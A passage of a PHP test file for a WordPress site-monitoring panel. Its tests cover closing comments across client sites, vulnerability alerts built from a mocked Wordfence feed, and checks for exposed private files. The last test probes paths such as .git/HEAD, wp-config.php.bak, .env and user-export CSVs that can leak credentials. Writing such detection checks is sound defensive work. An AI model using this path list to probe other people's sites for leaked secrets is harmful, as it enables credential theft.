            ->assertSee('Actualizar 1.5.0')->assertSee('abierta hasta las')->assertSee('Cerrar ya')
            ->assertSee('Apartado plugins/insert-headers-and-footers')->assertSee('2 hallazgos');
    }

    public function test_cerrar_comentarios_en_todas_solo_toca_webs_con_worker_2_12_y_abiertos(): void
    {
        $viejo = SitioWeb::create(['cliente_id' => $this->sitio->cliente_id, 'nombre' => 'Vieja', 'url' => 'https://vieja.test/', 'activo' => true, 'estado' => 'online']);
        EstadoSitio::create(['sitio_id' => $viejo->id, 'estado' => 'online', 'datos' => ['worker_version' => '2.11.0'], 'metricas' => [], 'codigo_http' => 200, 'tiempo_respuesta_ms' => 0]);
        EstadoSitio::create(['sitio_id' => $this->sitio->id, 'estado' => 'online', 'datos' => ['worker_version' => '2.12.0', 'comentarios_cerrados' => false], 'metricas' => [], 'codigo_http' => 200, 'tiempo_respuesta_ms' => 0]);
        Http::fake(fn (Request $req) => str_ends_with($req->url(), '/comentarios')
            ? Http::response(['success' => true, 'cerrados' => true])
            : Http::response(['success' => true, 'data' => ['worker_version' => '2.12.0', 'comentarios_cerrados' => true]]));
        $usuario = User::factory()->create();

        $this->actingAs($usuario)->get(route('webminder-panel.cerrojo.index'))->assertSee('abiertos')->assertSee('necesita worker 2.12');
        $this->actingAs($usuario)->post(route('webminder-panel.cerrojo.comentarios-todos'))->assertSessionHas('success');

        Http::assertSent(fn (Request $req) => $req->url() === 'https://acme.test/wp-json/webminder/v1/comentarios' && $req['cerrar'] === true);
        Http::assertNotSent(fn (Request $req) => str_contains($req->url(), 'vieja.test'));
        $this->assertTrue($this->sitio->estadoActual()->datos['comentarios_cerrados']);

        // Y se pueden volver a abrir web a web
        $this->actingAs($usuario)->post(route('webminder-panel.cerrojo.comentarios', $this->sitio), ['cerrar' => 0]);
        Http::assertSent(fn (Request $req) => str_ends_with($req->url(), '/comentarios') && $req['cerrar'] === false);
    }

    public function test_avisa_una_vez_de_los_fallos_conocidos_que_afectan_a_la_version_instalada(): void
    {
        config(['services.avisos.email' => 'yo@ongoing.test', 'mail.from.address' => 'watch@ongoing.test', 'services.wordfence.clave' => 'wf_prueba']);
        EstadoSitio::create(['sitio_id' => $this->sitio->id, 'estado' => 'online', 'metricas' => [], 'codigo_http' => 200, 'tiempo_respuesta_ms' => 0, 'datos' => [
            'wp_version' => '6.8.1',
            'plugins_list' => [['file' => 'akismet/akismet.php', 'name' => 'Akismet', 'version' => '4.9', 'author' => '', 'active' => true, 'update_available' => false, 'new_version' => null],
                ['file' => 'hola.php', 'name' => 'Hola', 'version' => '1.0', 'author' => '', 'active' => true, 'update_available' => false, 'new_version' => null],
                ['file' => 'popup-maker/popup-maker.php', 'name' => 'Popup Maker', 'version' => '1.24.0', 'author' => '', 'active' => true, 'update_available' => false, 'new_version' => null]],
            'themes' => [['slug' => 'astra', 'name' => 'Astra', 'version' => '4.1.0']],
        ]]);
        $sw = fn ($tipo, $slug, $desde, $hasta, $incl, $arreglo = []) => ['type' => $tipo, 'slug' => $slug, 'patched_versions' => $arreglo,
            'affected_versions' => ["$desde - $hasta" => ['from_version' => $desde, 'from_inclusive' => true, 'to_version' => $hasta, 'to_inclusive' => $incl]]];
        // Títulos con llaves y comillas escapadas: el lector por trozos no debe perder la cuenta
        $feed = json_encode([
            'a1' => ['id' => 'a1', 'title' => 'Akismet <= 5.0 - Escalada {de} privilegios "admin" \\', 'software' => [$sw('plugin', 'akismet', '*', '5.0', true, ['5.0.1'])]],
            'a2' => ['id' => 'a2', 'title' => 'Akismet < 4.0 - viejo', 'software' => [$sw('plugin', 'akismet', '*', '4.0', false, ['4.0'])]],
            'a3' => ['id' => 'a3', 'title' => 'Hola <= 1.0 - XSS }}', 'software' => [$sw('plugin', 'hola', '1.0', '1.0', true)]],
            'a4' => ['id' => 'a4', 'title' => 'Otro plugin', 'software' => [$sw('plugin', 'no-instalado', '*', '9', true)]],
            'a5' => ['id' => 'a5', 'title' => 'WordPress 6.8 - 6.8.2 - SSRF', 'software' => [$sw('core', 'wordpress', '6.8', '6.8.2', true, ['6.8.3'])]],
            'a6' => ['id' => 'a6', 'title' => 'Astra < 4.0', 'software' => [$sw('theme', 'astra', '*', '4.0', false, ['4.0'])]],
            'a7' => ['id' => 'a7', 'title' => 'Akismet <= 4.9 - CSRF', 'software' => [$sw('plugin', 'akismet', '*', '4.9', true, ['4.9.1'])]],
            '9fda5e15-fdf9-4b67-93d3-2dbfa94aefe9' => ['id' => '9fda5e15-fdf9-4b67-93d3-2dbfa94aefe9', 'title' => 'WordPress Core - All Known Versions - Cleartext', 'software' => [$sw('core', 'wordpress', '*', '*', true)]],
        ]);
        Http::fake(['www.wordfence.com/*' => function () use (&$feed) { return Http::response($feed); }]);

        $this->artisan('webminder:vulnerabilidades')->assertSuccessful();
        $this->artisan('webminder:vulnerabilidades')->assertSuccessful();

        Http::assertSent(fn (Request $req) => $req->hasHeader('Authorization', 'Bearer wf_prueba'));
        $correos = $this->correos();
        $this->assertCount(1, $correos); // la segunda vuelta no repite
        $texto = $correos[0]->getTextBody();
        $this->assertStringContainsString('5 fallos de seguridad: 4 cosas que actualizar en 1 webs', $correos[0]->getSubject());
        $this->assertStringContainsString('Escalada {de} privilegios "admin"', $texto);
        $this->assertStringContainsString('Akismet 4.9 → actualizar a la 5.0.1 o superior', $texto); // dos fallos, una línea, la versión más alta
        $this->assertStringContainsString('CSRF', $texto);
        $this->assertStringNotContainsString('All Known Versions', $texto);
        $this->assertStringContainsString('Popup Maker 1.24.0 → actualizar a la 1.25.0 o superior', $texto); // campaña, aunque el feed no la traiga
        $this->assertStringContainsString('SIN ARREGLO', $texto); // Hola 1.0
        $this->assertStringContainsString('SSRF', $texto);
        $this->assertStringNotContainsString('viejo', $texto);
        $this->assertStringNotContainsString('Astra', $texto);
        $this->assertSame(['core:wordpress', 'plugin:akismet', 'plugin:hola', 'theme:astra'], collect(array_keys(json_decode(file_get_contents(VulnerabilidadesService::indice()), true)))->sort()->values()->all());
        $this->actingAs(User::factory()->create())->get(route('webminder-panel.sitios.show', $this->sitio))->assertOk()
            ->assertSee('Fallos de seguridad conocidos')->assertSee('Arreglado en la 5.0.1');

        $feed = '<html>error</html>';
        $this->artisan('webminder:vulnerabilidades')->assertFailed();
        $this->assertNotEmpty(json_decode(file_get_contents(VulnerabilidadesService::indice()), true)); // sigue el de antes
        @unlink(VulnerabilidadesService::indice());
    }

    public function test_avisa_una_vez_de_archivos_privados_descargables_y_no_de_la_portada_con_200(): void
    {
        config(['services.avisos.email' => 'yo@ongoing.test', 'mail.from.address' => 'watch@ongoing.test']);
        $base = rtrim($this->sitio->url, '/');
        Http::fake([
            "$base/.git/HEAD" => Http::response("ref: refs/heads/main\n"),
            "$base/wp-config.php.bak" => Http::response("<?php\ndefine( 'DB_PASSWORD', 'x' );"),
            "$base/.env" => Http::response('<html><body>Portada con DB_PASSWORD en un post</body></html>'), // web que da 200 a todo
            "$base/wp-content/webtoffee_export/Usuarios%20Ongoing.csv" => Http::response("ID,user_login,user_pass\n1,admin,\$P\$x"),
            "$base/wp-content/webtoffee_export/pedidos.csv" => Http::response('<!DOCTYPE html><html>portada</html>'),
            "$base/*" => Http::response('No encontrado', 404),
        ]);

        $this->artisan('webminder:expuestos')->assertSuccessful(); // sin worker 2.13 no pide nada
        Http::assertNothingSent();
        EstadoSitio::create(['sitio_id' => $this->sitio->id, 'estado' => 'online', 'datos' => ['expuestos' => ['.git/HEAD', 'wp-config.php.bak', '.env', 'wp-content/webtoffee_export/Usuarios Ongoing.csv', 'wp-content/webtoffee_export/pedidos.csv']], 'metricas' => [], 'codigo_http' => 200, 'tiempo_respuesta_ms' => 0]);

        $this->artisan('webminder:expuestos')->assertSuccessful();
        $this->artisan('webminder:expuestos')->assertSuccessful();
        Http::assertNotSent(fn ($r) => str_ends_with($r->url(), '/dump.sql')); // no está en el disco: no se pide

        $correos = $this->correos();
        $this->assertCount(1, $correos); // la segunda vuelta no repite
        $texto = $correos[0]->getTextBody();
        $this->assertStringContainsString("$base/.git/HEAD", $texto);
        $this->assertStringContainsString("$base/wp-config.php.bak", $texto);
        $this->assertStringNotContainsString("$base/.env", $texto);
        $this->assertStringContainsString("$base/wp-content/webtoffee_export/Usuarios%20Ongoing.csv", $texto);
        $this->assertStringNotContainsString('pedidos.csv', $texto); // da la portada, no el CSV
    }
}
